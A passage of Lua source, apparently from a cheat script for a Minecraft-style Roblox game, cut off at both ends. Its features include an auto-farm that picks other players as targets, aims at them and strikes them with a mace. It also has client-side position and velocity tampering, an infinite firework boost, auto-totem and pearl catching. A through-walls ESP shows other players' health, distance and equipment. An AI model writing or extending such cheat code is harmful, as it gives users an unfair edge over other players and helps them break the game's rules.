F.phase = "ascend"
return
end
if tick - F.swapTry >= 6 then
F.swapTry = tick
swapChestArmor(true, false)
end
return
end

if phase == "glide" then
if state.gliding then
F.phase, F.phaseTick, F.lastPos = "dive", tick, nil
return
end
if not farmWearingElytra() then
F.phase, F.phaseTick = "equip", tick
return
end
if tick - F.phaseTick > 30 then
F.phase = "ascend"
return
end
farmHoldMace(state)
local eye = Controller.eye()
if eye then
local pred = farmIntercept(t, state.pos, 1.5)
local _, ay, ap = getBestAimPointAndAngles(eye, {feet = pred, width = t.width, height = t.height})
chainLook(ay, ap)
end
if tick - F.lastJump >= 3 then
pulseJump()
F.lastJump = tick
end
return
end

local remain = state.pos.Y - (t.feet.Y + farmHeight(t))
local speed = F.lastPos and (state.pos - F.lastPos).Magnitude or 1.5
F.lastPos = state.pos
speed = math.max(speed, 1.0)
if state.onGround or remain < -1 or tick - F.dropTick > 160 then
F.phase = "ascend"
return
end

if phase == "dive" then
if not state.gliding then
F.phase, F.phaseTick = "glide", tick
return
end
state.rocketTicks = K.ROCKET_TICKS or 36
farmHoldMace(state)
local eye = Controller.eye()
if not eye then return end
local pred = farmIntercept(t, state.pos, speed)
local _, ay, ap = getBestAimPointAndAngles(eye, {feet = pred, width = t.width, height = t.height})
chainLook(ay, ap)
local goal = pred + Vector3.new(0, farmHeight(t) * 0.5, 0)
local lead = math.max(FARM.UNEQUIP_MIN, speed * FARM.UNEQUIP_TICKS + FARM.REACH)
local fall = tonumber(state.fallDistance) or 0
if (goal - eye).Magnitude <= lead and fall > K.maceMinFall + 1 then
if swapChestArmor(false, false) then F.phase, F.phaseTick = "strike", tick end
end
return
end

if phase ~= "strike" then
F.phase = "ascend"
return
end

if not farmWearingElytra() or tick - F.phaseTick >= 4 then state.gliding = false end
if F.stunHold then
if tick < F.stunHold.untilTick then
local hp = F.stunHold.pos
state.pos, state.prev = hp, hp
state.vel = Vector3.new(0, 0, 0)
state.onGround = false
return
end
F.stunHold = nil
end

local pred = farmPredict(t, farmFallTicks(math.max(remain - 3, 0), state.vel.Y))
local dx, dz = pred.X - state.pos.X, pred.Z - state.pos.Z
if F.aligns < FARM.MAX_ALIGNS and dx * dx + dz * dz > 6.25 then
F.aligns = F.aligns + 1
local moved = Vector3.new(pred.X, state.pos.Y, pred.Z)
local shift = moved - state.pos
if shift.Magnitude > FARM.STEP then moved = state.pos + shift.Unit * FARM.STEP end
if NAV.rayClear(state.pos, moved) then
state.pos, state.prev = moved, moved
state.vel = Vector3.new(0, state.vel.Y, 0)
end
end

local eye = Controller.eye()
if not eye then return end
local fall = tonumber(state.fallDistance) or 0
if not state.gliding and fall > K.maceMinFall then
local aimYaw, aimPitch = farmReach(eye, t, -speed)
if aimYaw then
local res = farmSmash(state, t, aimYaw, aimPitch)
if res == 2 then
F.smashed, F.smashTick = true, tick
elseif res == 1 then
F.stunHold = {pos = state.pos, untilTick = tick + 3}
end
end
end
end

-- [PROF] per-function timings inside Auto Farm (nested calls overlap in the report)
farmMace = K.profWrap("farm.farmMace", farmMace)
farmGearOk = K.profWrap("farm.farmGearOk", farmGearOk)
farmSample = K.profWrap("farm.farmSample", farmSample)
farmEat = K.profWrap("farm.farmEat", farmEat)
farmCheckHit = K.profWrap("farm.farmCheckHit", farmCheckHit)
farmPick = K.profWrap("farm.farmPick", farmPick)
farmCycle = K.profWrap("farm.farmCycle", farmCycle)
farmFlee = K.profWrap("farm.farmFlee", farmFlee)
farmLift = K.profWrap("farm.farmLift", farmLift)
farmRise = K.profWrap("farm.farmRise", farmRise)
findTargetById = K.profWrap("farm.findTargetById", findTargetById)

local function onFarmTick(state)
if F.landDest then
if state and isAlive() then
if farmStep(state, F.landDest, FARM.STEP) then
F.landDest, F.lifted, F.holdPos = nil, false, nil
end
else
F.landDest = nil
end
return
end
if not K.farmOn then
if F.active then farmStop(state) end
return
end
if not F.active then
F.active = true
F.warmUntil = Controller.tickCount + FARM.WARM_TICKS
end
if not state or not isAlive() then
F.target, F.pending, F.holdPos, F.lifted = nil, nil, nil, false
F.liftDest, F.fleeDest, F.landDest = nil, nil, nil
F.smashed, F.watched, F.eatStarted = false, false, false
F.phase = "pick"
return
end
if not u116_queue and not bindHandsQueues() then
farmSay("queue", "Hands queue not found", 8)
return
end

local tick = Controller.tickCount
local now = os.clock()

if now - F.lastBind > FARM.REBIND_SECONDS then
F.lastBind = now
local t0Bind = os.clock()
bindHandsQueues()
bindTargetQueue()
K.profAdd("farm.rebind", (os.clock() - t0Bind) * 1000)
end

if K.elyTarget and K.elyStop then pcall(K.elyStop) end
if K.tmTarget and K.tmStop then pcall(K.tmStop, nil, true) end
if K.spearTarget and K.spearStop then pcall(K.spearStop, nil, true) end
if K.lungeBusy then return end

if not farmMace(20) then
farmSay("mace", "Put a mace in your hotbar", 15)
farmLand(state)
return
end

if tick >= F.gearCheck then
F.gearCheck = tick + 10
F.gearOk, F.gearMsg = farmGearOk()
end
if not F.gearOk then
farmSay("gear", F.gearMsg, 10)
farmLand(state)
return
end

farmSample(tick)
if tick < F.warmUntil then return end

if farmEat(state, now) then return end

if farmBusy(F.phase) then
F.busySince = F.busySince or now
if now - F.busySince > FARM.BUSY_SECONDS then
farmUnstick()
F.busySince = now
end
if F.phase == "dive" or F.phase == "strike" then F.phase = "ascend" end
farmFreeze(state)
return
end
F.busySince = nil

local t = F.target ~= nil and findTargetById(F.target) or nil
farmCheckHit(t)
if F.target ~= nil and (not t or not farmAlive(t)) then
farmDropTarget(false)
t = nil
end
if t and now - F.since >= FARM.HIT_SECONDS then
if F.hits == 0 then
farmDropTarget(true)
t = nil
else
F.since, F.hits = now, 0
end
end

if not t then
if F.phase ~= "wait" or tick >= F.nextPick then
F.nextPick = tick + 5
t = farmPick(state)
if not t and next(F.skip) ~= nil then
table.clear(F.skip)
t = farmPick(state)
end
end
if not t then
if F.phase ~= "wait" then
F.phase = "wait"
F.holdPos = nil
farmLift(state)
end
farmSay("wait", "Waiting for available players", 12)
if not farmRise(state) then farmFreeze(state) end
return
end
F.target, F.since, F.hits, F.pending = t.id, now, 0, nil
F.phase, F.holdPos, F.smashed, F.watched = "ascend", nil, false, false
F.said.wait = nil
end

local why = nil
if farmInWeb(t) then
why = "web"
elseif farmHeadroom(t.feet, farmHeight(t)) < FARM.MIN_CLEAR then
why = "roof"
end
if why then
if F.phase ~= "hold" then
F.phase, F.holdSince = "hold", now
F.holdPos = nil
if F.lifted then F.holdPos = state.pos else farmLift(state) end
end
if now - F.holdSince >= FARM.HOLD_SECONDS then
farmDropTarget(true)
return
end
if not farmRise(state) then farmFreeze(state) end
return
elseif F.phase == "hold" then
F.since = F.since + (now - F.holdSince)
F.phase, F.holdPos = "ascend", nil
end

local phase = F.phase
if phase ~= "ascend" and phase ~= "equip" and phase ~= "glide" and phase ~= "dive" and phase ~= "strike" then
F.phase = "ascend"
return
end
farmCycle(state, t, tick, now)
end

table.insert(Controller.beforeTick, 1, K.guard("Auto Farm", onFarmTick))
Log("INFO", "feature registered: Auto Farm")
end
end


do
local function defOf(item)
local ok, def = pcall(Items.def, item)
return ok and def or nil
end

local function pulseJump()
Input.setVirtual("jump", true)
task.delay(0.08, function() Input.setVirtual("jump", false) end)
end

local function chestIsElytra()
local chest = Hands.inv.armor and Hands.inv.armor.chest
return chest ~= nil and chest.id == "elytra"
end


K.lastGlideJump = -100

local function onGlideTick(state)
if not K.autoGlideOn or K.farmOn or not state or not isAlive() then return end
if K.elyTarget or clutchJob or state.gliding or state.onGround or state.inWater then return end
if (tonumber(state.fallDistance) or 0) < 0.6 then return end
if not state.vel or state.vel.Y >= 0 then return end
if not chestIsElytra() then return end
local tick = Controller.tickCount
if tick - K.lastGlideJump < 8 then return end
K.lastGlideJump = tick
pulseJump()
end


K.ROCKET_TICKS = 36

local function onBoostTick(state)
if not carts.inf.on or K.infType ~= "Toggle" or not state or not isAlive() then return end
if state.gliding and (tonumber(state.rocketTicks) or 0) < 6 then
state.rocketTicks = K.ROCKET_TICKS
end
end

carts.inf.start = function()
local state = Controller.state
if K.infType ~= "Button" or not state or not isAlive() then return end
if not state.gliding then
notify("Infinite Firework Boost", "Glide first")
return
end
state.rocketTicks = K.ROCKET_TICKS
end


local function onWindFeetTick(state)
if not K.windFeetOn or not state or not isAlive() or not u116_queue then return end
if (tonumber(u116_queue.uses) or 0) < 1 then return end
if xbowJob or shieldJob or gapJob or clutchJob or webJob or maceJob or pearlJob or K.sideJob() or K.elyTarget then return end
local held = hotbarAt(Hands.inv.selected)
if not (held and held.id == "wind_charge") then return end
silentLook(Controller.yaw, -math.rad(89.5))
if state.onGround and not state.inWater then pulseJump() end
end


K.totemLast = -100
K.totemBusy = false

local function isTotemStack(stack)
local def = stack and defOf(stack)
return def ~= nil and def.kind == "totem"
end

local function onTotemTick(state)
if not K.autoTotemOn or K.farmOn or not state or not isAlive() or not u116_queue or K.totemBusy then return end
if isTotemStack(Hands.inv.offhand) then return end
local tick = Controller.tickCount
if tick - K.totemLast < 5 then return end
if u116_queue.select or (u116_queue.swaps or 0) > 0 or (u116_queue.attacks or 0) > 0 or (u116_queue.uses or 0) > 0 then return end
local slot = findHotbarSlot(isTotemStack)
if slot then
local previous = Hands.inv.selected
if previous ~= slot then
u116_queue.select = slot
K.pendingRestore = {slot = previous, tick = tick + 1}
end
u116_queue.swaps = (u116_queue.swaps or 0) + 1
K.totemLast = tick
return
end
if K.potionBusy then return end
local invIndex = nil
for k, item in pairs(Hands.inv.inventory or {}) do
if type(k) == "number" and isTotemStack(item) then
invIndex = k
break
end
end
if not invIndex then return end
K.totemLast = tick
K.totemBusy = true
task.spawn(function()
pcall(function()
local invSlot = invIndex + 10
Net.send({a = "inv", op = "open"})
task.wait(0.1)
invClick(invSlot)
if waitFor(function() return isTotemStack(Hands.inv.cursor) end, 0.8) then
invClick(10)
waitFor(function() return isTotemStack(Hands.inv.offhand) end, 0.8)
if Hands.inv.cursor ~= nil then
invClick(invSlot)
waitFor(function() return Hands.inv.cursor == nil end, 0.8)
end
end
Net.send({a = "inv", op = "close"})
task.wait(0.1)
end)
K.totemBusy = false
end)
end

table.insert(Controller.beforeTick, 1, K.guard("Wind Charge At Feet", onWindFeetTick))
table.insert(Controller.beforeTick, math.min(5, #Controller.beforeTick + 1), K.guard("Auto Totem", onTotemTick))
table.insert(Controller.beforeTick, math.min(6, #Controller.beforeTick + 1), K.guard("Auto Elytra Glide", onGlideTick))
table.insert(Controller.beforeTick, math.min(7, #Controller.beforeTick + 1), K.guard("Infinite Firework Boost", onBoostTick))
Log("INFO", "feature registered: Elytra Glide, Infinite Boost, Wind Charge At Feet, Auto Totem")
end




do
local GOLD = Color3.fromRGB(255, 190, 45)
local GOLD_LIGHT_C = Color3.fromRGB(255, 225, 125)
local GOLD_DIM = Color3.fromRGB(120, 88, 20)
local HS = game:GetService("HttpService")
local ARMOR_SLOTS = {"head", "chest", "legs", "feet"}
local BLOCK_STUDS = tonumber(Config.BLOCK) or 3

local okIcons, Icons = pcall(function()
local client = LP:WaitForChild("PlayerScripts"):FindFirstChild("Client")
local module = client and client:FindFirstChild("UI")
module = module and module:FindFirstChild("Framework")
module = module and module:FindFirstChild("Icons")
if module and module:IsA("ModuleScript") then
local ok, result = pcall(require, module)
if ok and type(result) == "table" and type(result.fill) == "function" then return result end
end
return acquire("Icons", {"Icons", "UI.Framework.Icons"}, function(m)
return type(m) == "table" and type(m.fill) == "function"
end)
end)
if not okIcons then Icons = nil end

local gui = Instance.new("ScreenGui")
gui.Name = "CysenseEsp"
gui.ResetOnSpawn = false
gui.IgnoreGuiInset = true
gui.DisplayOrder = 5
gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
gui.Parent = LP:WaitForChild("PlayerGui")
K.espGui = gui

local rows = {}
local fx = {}

local function decodeStack(raw)
if type(raw) ~= "string" or raw == "" then return nil end
local ok, value = pcall(HS.JSONDecode, HS, raw)
if ok and type(value) == "table" then return value end
return nil
end

local function line(parent, order, size, bold)
local label = Instance.new("TextLabel")
label.Size = UDim2.new(1, 0, 0, size + 4)
label.BackgroundTransparency = 1
label.TextColor3 = GOLD_LIGHT_C
label.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
label.TextStrokeTransparency = 0.25
label.TextSize = size
label.Font = bold and Enum.Font.GothamBold or Enum.Font.GothamMedium
label.RichText = true
label.Text = ""
label.Visible = false
label.LayoutOrder = order
label.Parent = parent
return label
end

local function makeSlot(parent, order)
local slot = Instance.new("Frame")
slot.Size = UDim2.new(0, 28, 0, 34)
slot.BackgroundTransparency = 1
slot.LayoutOrder = order
slot.Visible = false
slot.Parent = parent
local iconBox = Instance.new("Frame")
iconBox.Size = UDim2.new(0, 28, 0, 28)
iconBox.ZIndex = 3
iconBox.BackgroundColor3 = Color3.fromRGB(28, 22, 8)
iconBox.BackgroundTransparency = 0.3
iconBox.BorderSizePixel = 0
iconBox.Parent = slot
local corner = Instance.new("UICorner")
corner.CornerRadius = UDim.new(0, 4)
corner.Parent = iconBox
local stroke = Instance.new("UIStroke")
stroke.Color = GOLD_DIM
stroke.Thickness = 1
stroke.Parent = iconBox
local barBack = Instance.new("Frame")
barBack.Size = UDim2.new(0, 24, 0, 3)
barBack.Position = UDim2.new(0, 2, 0, 30)
barBack.BackgroundColor3 = Color3.fromRGB(20, 16, 6)
barBack.BorderSizePixel = 0
barBack.Visible = false
barBack.Parent = slot
local barFill = Instance.new("Frame")
barFill.Size = UDim2.new(1, 0, 1, 0)
barFill.BackgroundColor3 = GOLD
barFill.BorderSizePixel = 0
barFill.Parent = barBack
return {slot = slot, iconBox = iconBox, barBack = barBack, barFill = barFill, key = nil}
end

local function setSlot(slotData, stack)
local key = ""
if type(stack) == "table" and stack.id then
key = tostring(stack.id) .. "|" .. tostring(stack.dmg) .. "|" .. tostring(stack.count)
end
if slotData.key == key then return end
slotData.key = key
for _, child in ipairs(slotData.iconBox:GetChildren()) do
if child:IsA("GuiObject") then child:Destroy() end
end
if key == "" then
slotData.slot.Visible = false
return
end
slotData.slot.Visible = true
local drawn = false
if Icons then
local view = table.clone(stack)
view.ench = view.ench or {}
view.dmg = nil
drawn = pcall(Icons.fill, slotData.iconBox, view, {ZIndex = 3})
if drawn and not slotData.iconBox:FindFirstChildWhichIsA("GuiObject") then drawn = false end
end
if not drawn then
local fallback = Instance.new("TextLabel")
fallback.Size = UDim2.new(1, 0, 1, 0)
fallback.BackgroundTransparency = 1
fallback.Font = Enum.Font.GothamBold
fallback.TextSize = 9
fallback.TextColor3 = GOLD_LIGHT_C
fallback.ZIndex = 4
fallback.Text = tostring(stack.id):sub(1, 4)
fallback.Parent = slotData.iconBox
end
local okDur, left, max = pcall(Items.durabilityLeft, stack)
if okDur and left and max and max > 0 then
local ratio = math.clamp(left / max, 0, 1)
slotData.barFill.Size = UDim2.new(ratio, 0, 1, 0)
slotData.barFill.BackgroundColor3 = GOLD_DIM:Lerp(GOLD, ratio)
slotData.barBack.Visible = true
else
slotData.barBack.Visible = false
end
end

local function createRow()
local holder = Instance.new("Frame")
holder.AnchorPoint = Vector2.new(0.5, 1)
holder.BackgroundTransparency = 1
holder.Size = UDim2.fromOffset(200, 0)
holder.AutomaticSize = Enum.AutomaticSize.Y
holder.Visible = false
holder.Parent = gui
local layout = Instance.new("UIListLayout")
layout.HorizontalAlignment = Enum.HorizontalAlignment.Center
layout.SortOrder = Enum.SortOrder.LayoutOrder
layout.Padding = UDim.new(0, 1)
layout.Parent = holder
local scale = Instance.new("UIScale")
scale.Parent = holder
local row = {holder = holder, scale = scale, last = {}, raw = {}, armor = {}}
row.name = line(holder, 1, 14, true)
row.hearts = line(holder, 2, 13, false)
row.stats = line(holder, 3, 12, true)
row.items = Instance.new("Frame")
row.items.Size = UDim2.new(1, 0, 0, 34)
row.items.BackgroundTransparency = 1
row.items.LayoutOrder = 4
row.items.Visible = false
row.items.Parent = holder
local itemsLayout = Instance.new("UIListLayout")
itemsLayout.FillDirection = Enum.FillDirection.Horizontal
itemsLayout.HorizontalAlignment = Enum.HorizontalAlignment.Center
itemsLayout.SortOrder = Enum.SortOrder.LayoutOrder
itemsLayout.Padding = UDim.new(0, 2)
itemsLayout.Parent = row.items
row.slots = {
off = makeSlot(row.items, 1),
head = makeSlot(row.items, 2),
chest = makeSlot(row.items, 3),
legs = makeSlot(row.items, 4),
feet = makeSlot(row.items, 5),
held = makeSlot(row.items, 6),
}
return row
end

local function setText(row, key, label, text)
if row.last[key] ~= text then
row.last[key] = text
label.Text = text
end
label.Visible = text ~= ""
end

local function heartsText(health, maxHealth)
local full = math.clamp(math.ceil(health / 2), 0, math.ceil(maxHealth / 2))
local empty = math.ceil(maxHealth / 2) - full
return '<font color="#FFBE2D">' .. string.rep("\226\153\165", full) .. '</font><font color="#78580F">'
.. string.rep("\226\153\165", empty) .. "</font>"
end

local function nameText(player, char)
local display = char:GetAttribute("DisplayName")
if type(display) ~= "string" or display == "" then display = player.DisplayName end
if K.espNameType == "Username" then return player.Name end
if K.espNameType == "Both" and display ~= player.Name then return display .. " (@" .. player.Name .. ")" end
return display
end

local function updateItems(row, char)
local held, off, armorRaw = char:GetAttribute("Held"), char:GetAttribute("Offhand"), char:GetAttribute("Armor")
if row.raw.held ~= held then row.raw.held = held; row.heldStack = decodeStack(held) end
if row.raw.off ~= off then row.raw.off = off; row.offStack = decodeStack(off) end
if row.raw.armor ~= armorRaw then row.raw.armor = armorRaw; row.armorStack = decodeStack(armorRaw) or {} end
setSlot(row.slots.off, row.offStack)
for _, name in ipairs(ARMOR_SLOTS) do setSlot(row.slots[name], row.armorStack and row.armorStack[name]) end
setSlot(row.slots.held, row.heldStack)
end


local MAX_HIGHLIGHTS = 28
local fxFolder = nil

local function getFxFolder()
local camera = workspace.CurrentCamera
if not fxFolder or fxFolder.Parent ~= camera then
if fxFolder then pcall(function() fxFolder:Destroy() end) end
fxFolder = Instance.new("Folder")
fxFolder.Name = "CysenseFx"
fxFolder.Parent = camera
end
return fxFolder
end

local function dropHighlight(entry)
if entry.highlight then pcall(function() entry.highlight:Destroy() end) end
entry.highlight = nil
end

local function dropAdorns(entry)
for _, adorn in pairs(entry.adorns or {}) do pcall(function() adorn:Destroy() end) end
entry.adorns = {}
end

local function dropBox(entry)
if entry.box then pcall(function() entry.box:Destroy() end) end
entry.box = nil
end

local function clearFx(char)
local entry = fx[char]
if not entry then return end
dropHighlight(entry)
dropAdorns(entry)
dropBox(entry)
for part, original in pairs(entry.parts or {}) do
if part.Parent then
pcall(function()
part.Material = original.Material
part.Color = original.Color
end)
end
end
fx[char] = nil
end

local function bodyPart(part)
return part:IsA("BasePart") and part.Transparency < 1 and part.Name ~= "HumanoidRootPart"
end

local function chamsFallback(entry, char)
if os.clock() - entry.stamp < 0.5 then return end
entry.stamp = os.clock()
local folder = getFxFolder()
for part, adorn in pairs(entry.adorns) do
if not part:IsDescendantOf(char) or part.Transparency >= 1 or adorn.Parent ~= folder then
adorn:Destroy()
entry.adorns[part] = nil
end
end
for _, part in ipairs(char:GetDescendants()) do
if bodyPart(part) then
local adorn = entry.adorns[part]
if not adorn then
adorn = Instance.new("BoxHandleAdornment")
adorn.Adornee = part
adorn.AlwaysOnTop = true
adorn.ZIndex = 5
adorn.Color3 = GOLD
adorn.Transparency = 0.5
adorn.Parent = folder
entry.adorns[part] = adorn
end
adorn.Size = part.Size
end
end
end

local function boxFallback(entry, char)
local camera = workspace.CurrentCamera
local ok, cf, size = pcall(char.GetBoundingBox, char)
if not ok then dropBox(entry) return end
local minX, minY, maxX, maxY = math.huge, math.huge, -math.huge, -math.huge
for x = -1, 1, 2 do
for y = -1, 1, 2 do
for z = -1, 1, 2 do
local point = camera:WorldToViewportPoint(cf:PointToWorldSpace(Vector3.new(size.X * x, size.Y * y, size.Z * z) / 2))
if point.Z <= 0 then
if entry.box then entry.box.Visible = false end
return
end
minX, minY = math.min(minX, point.X), math.min(minY, point.Y)
maxX, maxY = math.max(maxX, point.X), math.max(maxY, point.Y)
end
end
end
if not entry.box then
local box = Instance.new("Frame")
box.BackgroundTransparency = 1
box.BorderSizePixel = 0
local stroke = Instance.new("UIStroke")
stroke.Color = GOLD
stroke.Thickness = 1.5
stroke.Parent = box
box.Parent = gui
entry.box = box
end
entry.box.Position = UDim2.fromOffset(minX, minY)
entry.box.Size = UDim2.fromOffset(maxX - minX, maxY - minY)
entry.box.Visible = true
end

local function applyFx(char, kind, hasSlot)
local entry = fx[char]
if entry and entry.kind ~= kind then
clearFx(char)
entry = nil
end
if not entry then
entry = {kind = kind, parts = {}, adorns = {}, stamp = 0, checked = 0}
fx[char] = entry
end
if kind == "Forcefield" then
if os.clock() - entry.stamp > 0.5 then
entry.stamp = os.clock()
for _, part in ipairs(char:GetDescendants()) do
if bodyPart(part) then
if not entry.parts[part] then
entry.parts[part] = {Material = part.Material, Color = part.Color}
end
part.Material = Enum.Material.ForceField
part.Color = GOLD
end
end
end
return
end
if os.clock() - entry.checked > 0.5 then
entry.checked = os.clock()
entry.foreign = char:FindFirstChildWhichIsA("Highlight", true) ~= nil
local count = #char:GetDescendants()
if count ~= entry.count then
entry.count = count
dropHighlight(entry)
end
end
if not hasSlot or entry.foreign then
dropHighlight(entry)
if kind == "Chams" then
chamsFallback(entry, char)
else
boxFallback(entry, char)
end
return
end
dropAdorns(entry)
dropBox(entry)
local folder = getFxFolder()
if not entry.highlight or entry.highlight.Parent ~= folder then
dropHighlight(entry)
local highlight = Instance.new("Highlight")
highlight.Name = "CysenseEspHighlight"
highlight.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
highlight.Adornee = char
highlight.Parent = folder
entry.highlight = highlight
end
local highlight = entry.highlight
highlight.Adornee = char
highlight.Enabled = true
highlight.OutlineColor = kind == "Chams" and GOLD_LIGHT_C or GOLD
highlight.FillColor = GOLD
highlight.FillTransparency = kind == "Chams" and 0.25 or 1
highlight.OutlineTransparency = kind == "Chams" and 0.55 or 0
end

local function highlightSlots(cameraPos)
local list = {}
for _, player in ipairs(Players:GetPlayers()) do
local char = player ~= LP and player.Character
local root = char and (char.PrimaryPart or char:FindFirstChild("Head") or char:FindFirstChildWhichIsA("BasePart"))
if root and char:GetAttribute("Alive") ~= false and char:GetAttribute("Gamemode") ~= "spectator" then
table.insert(list, {char = char, dist = (root.Position - cameraPos).Magnitude})
end
end
table.sort(list, function(a, b) return a.dist < b.dist end)
local slots = {}
for i = 1, math.min(#list, MAX_HIGHLIGHTS) do slots[list[i].char] = true end
return slots
end

local function hideRow(row)
if row and row.holder.Visible then row.holder.Visible = false end
end

local errorCount = 0

local function render()
local wantText = K.espName or K.espDist or K.espHealth or K.espItems
local camera = workspace.CurrentCamera
if not camera or (not wantText and not K.espChar) then
for _, row in pairs(rows) do hideRow(row) end
for char in pairs(fx) do clearFx(char) end
return
end
local cameraPos = camera.CFrame.Position
local seen = {}
local slots = K.espChar and highlightSlots(cameraPos) or {}
for _, player in ipairs(Players:GetPlayers()) do
if player ~= LP then
local char = player.Character
local row = rows[player]
local head = char and (char:FindFirstChild("Head") or char.PrimaryPart or char:FindFirstChildWhichIsA("BasePart"))
local alive = char and char:GetAttribute("Alive") ~= false and char:GetAttribute("Gamemode") ~= "spectator"
local studs = head and (head.Position - cameraPos).Magnitude
local inRange = studs and studs / BLOCK_STUDS <= K.espRange
if head and alive and inRange then
seen[char] = true
if K.espChar then applyFx(char, K.espCharType, slots[char] == true) elseif fx[char] then clearFx(char) end
local pos, onScreen = camera:WorldToViewportPoint(head.Position + Vector3.new(0, 1.4, 0))
if wantText and onScreen and pos.Z > 0 then
if not row then
row = createRow()
rows[player] = row
end
row.holder.Position = UDim2.fromOffset(pos.X, pos.Y)
row.scale.Scale = math.clamp(1 - (studs - 60) / 260, 0.6, 1)
setText(row, "name", row.name, K.espName and nameText(player, char) or "")
local health = tonumber(char:GetAttribute("Health")) or 0
local maxHealth = tonumber(char:GetAttribute("MaxHealth")) or 20
local absorption = tonumber(char:GetAttribute("Absorption")) or 0
local showHearts = K.espHealth and (K.espHealthType == "Hearts" or K.espHealthType == "Both")
local showHealthText = K.espHealth and (K.espHealthType == "Text" or K.espHealthType == "Both")
setText(row, "hearts", row.hearts, showHearts and heartsText(health, maxHealth) or "")
local parts = {}
if showHealthText then
local text = string.format("%.1f HP", health)
if absorption > 0 then text = text .. string.format(" +%.1f", absorption) end
table.insert(parts, text)
end
if K.espDist then
if K.espDistType == "Studs" then
table.insert(parts, string.format("%d studs", math.floor(studs + 0.5)))
else
table.insert(parts, string.format("%.1f blocks", studs / BLOCK_STUDS))
end
end
setText(row, "stats", row.stats, table.concat(parts, "  |  "))
row.items.Visible = K.espItems
if K.espItems then updateItems(row, char) end
row.holder.Visible = true
else
hideRow(row)
end
else
hideRow(row)
if char and fx[char] then clearFx(char) end
end
end
end
for char in pairs(fx) do
if not seen[char] then clearFx(char) end
end
end

K.profRenderTimed = K.profWrap("ESP render", render)
track(RunService.RenderStepped:Connect(function()
local ok, err = pcall(K.profRenderTimed)
if not ok then
errorCount = errorCount + 1
if errorCount <= 3 then Log("ERROR", "esp: " .. tostring(err)) end
end
end))

track(Players.PlayerRemoving:Connect(function(player)
local row = rows[player]
if row then row.holder:Destroy() end
rows[player] = nil
if player.Character then clearFx(player.Character) end
end))

function K.espUnload()
for char in pairs(fx) do clearFx(char) end
if fxFolder then fxFolder:Destroy() end
if K.espGui then K.espGui:Destroy() end
end
Log("INFO", "feature registered: Player ESP")
end





K.PEARL_SPEED = 1.5
K.pearlDelay = 3
K.horizontalAngle = 40

local function isPearlStack(stack)
return type(stack) == "table" and stack.id == "ender_pearl"
end

local function isWindStack(stack)
return type(stack) == "table" and stack.id == "wind_charge"
end


local function inherited(vel, airborne)
return Vector3.new(vel.X, airborne and vel.Y or 0, vel.Z)
end

local function liveState()
local state = Controller.state
return Vector3.new(state.vel.X, state.vel.Y, state.vel.Z), not state.onGround
end


local function playerAt(eye, vel, k, airborne)
if not airborne then return eye, vel end
local pos, v = eye, vel
for _ = 1, k do
pos = pos + v
v = Vector3.new(v.X * 0.91, (v.Y - 0.08) * 0.98, v.Z * 0.91)
end
return pos, v
end

local function pearlPath(p0, v0, steps)
local pts, pos, vel = {[0] = p0}, p0, v0
for k = 1, steps do
pos = pos + vel
vel = Vector3.new(vel.X * 0.99, vel.Y * 0.99 - 0.03, vel.Z * 0.99)
pts[k] = pos
end
return pts
end

local function throwDir(yaw, pitch)
local c = math.cos(pitch)
return Vector3.new(-math.sin(yaw) * c, math.sin(pitch), -math.cos(yaw) * c)
end


local function catchResidual(eye, vel, airborne, yaw, pitch, d, n)
local pts = pearlPath(eye - Vector3.new(0, 0.1, 0), throwDir(yaw, pitch) * K.PEARL_SPEED + inherited(vel, airborne), n)
local eyeD, velD = playerAt(eye, vel, d, airborne)
local q = pts[n] - eyeD - inherited(velD, airborne) * (n - d)
return q.Magnitude - K.PEARL_SPEED * (n - d), pts, q, eyeD
end

local function blockedPath(pts, n)
for k = 0, n - 1 do
local seg = pts[k + 1] - pts[k]
local len = seg.Magnitude
if len > 1e-6 and World.blockRay(pts[k], seg.Unit, len, {"Solid"}) then return true end
end
return false
end




local function planCatch(horizontal, eye, vel, airborne, yaw)
local dPref = K.pearlDelay
local candidates = {}
local origin = eye - Vector3.new(0, 0.1, 0)
local inheritedVel = inherited(vel, airborne)
local function pathAt(pitch, steps)
return pearlPath(origin, throwDir(yaw, pitch) * K.PEARL_SPEED + inheritedVel, steps)
end
for _, dd in ipairs({dPref, dPref - 1, dPref + 1, dPref - 2, dPref + 2}) do
if dd >= 2 then
local eyeD, velD = playerAt(eye, vel, dd, airborne)
local drift = inherited(velD, airborne)
local function resid(pts, n)
return (pts[n] - eyeD - drift * (n - dd)).Magnitude - K.PEARL_SPEED * (n - dd)
end
if not horizontal then
local maxN = dd + 60
local pts = pathAt(math.pi / 2, maxN)
for n = dd + 1, maxN do
local r = resid(pts, n)
if r <= 0 then
local rPrev = n - 1 > dd and resid(pts, n - 1) or math.huge
local pick = math.abs(rPrev) < math.abs(r) and n - 1 or n
candidates[#candidates + 1] = {n = pick, d = dd, pitch = math.pi / 2,
score = math.max(0, math.min(math.abs(r), math.abs(rPrev)) - 0.25) * 4 + 0.08 * math.abs(dd - dPref)}
break
end
end
else
local pitch0 = math.rad(K.horizontalAngle)
local lo = math.max(math.rad(10), pitch0 - math.rad(20))
local hi = math.min(math.rad(85), pitch0 + math.rad(20))
local maxN = dd + 50
local ptsLo, ptsHi = pathAt(lo, maxN), pathAt(hi, maxN)
for n = dd + 2, maxN do
local signLo = resid(ptsLo, n) <= 0
local signHi = resid(ptsHi, n) <= 0
if signLo ~= signHi then
local a, b = lo, hi
for _ = 1, 16 do
local mid = (a + b) / 2
if (resid(pathAt(mid, n), n) <= 0) == signLo then a = mid else b = mid end
end
local pitch = (a + b) / 2
candidates[#candidates + 1] = {n = n, d = dd, pitch = pitch,
score = math.abs(pitch - pitch0) * 2 + 0.05 * math.abs(dd - dPref) + 0.02 * n}
end
end
end
end
end
table.sort(candidates, function(x, y) return x.score < y.score end)
for index, c in ipairs(candidates) do
if index > 30 then break end
local _, pts, q, eyeD = catchResidual(eye, vel, airborne, yaw, c.pitch, c.d, c.n)
if not blockedPath(pts, c.n) and q.Magnitude > 1e-3 and not World.blockRay(eyeD, q.Unit, q.Magnitude, {"Solid"}) then
c.yaw = yaw
return c
end
end
return nil
end

local function finishPearl(job)
if u116_queue and job.prevSlot and Hands.inv.selected ~= job.prevSlot then u116_queue.select = job.prevSlot end
pearlJob = nil
end

local function onPearlTick(state)
local job = pearlJob
if not job then return end
if not state or not isAlive() or not u116_queue then
finishPearl(job)
return
end
local tick = Controller.tickCount
local plan = job.plan
if job.phase == 1 then
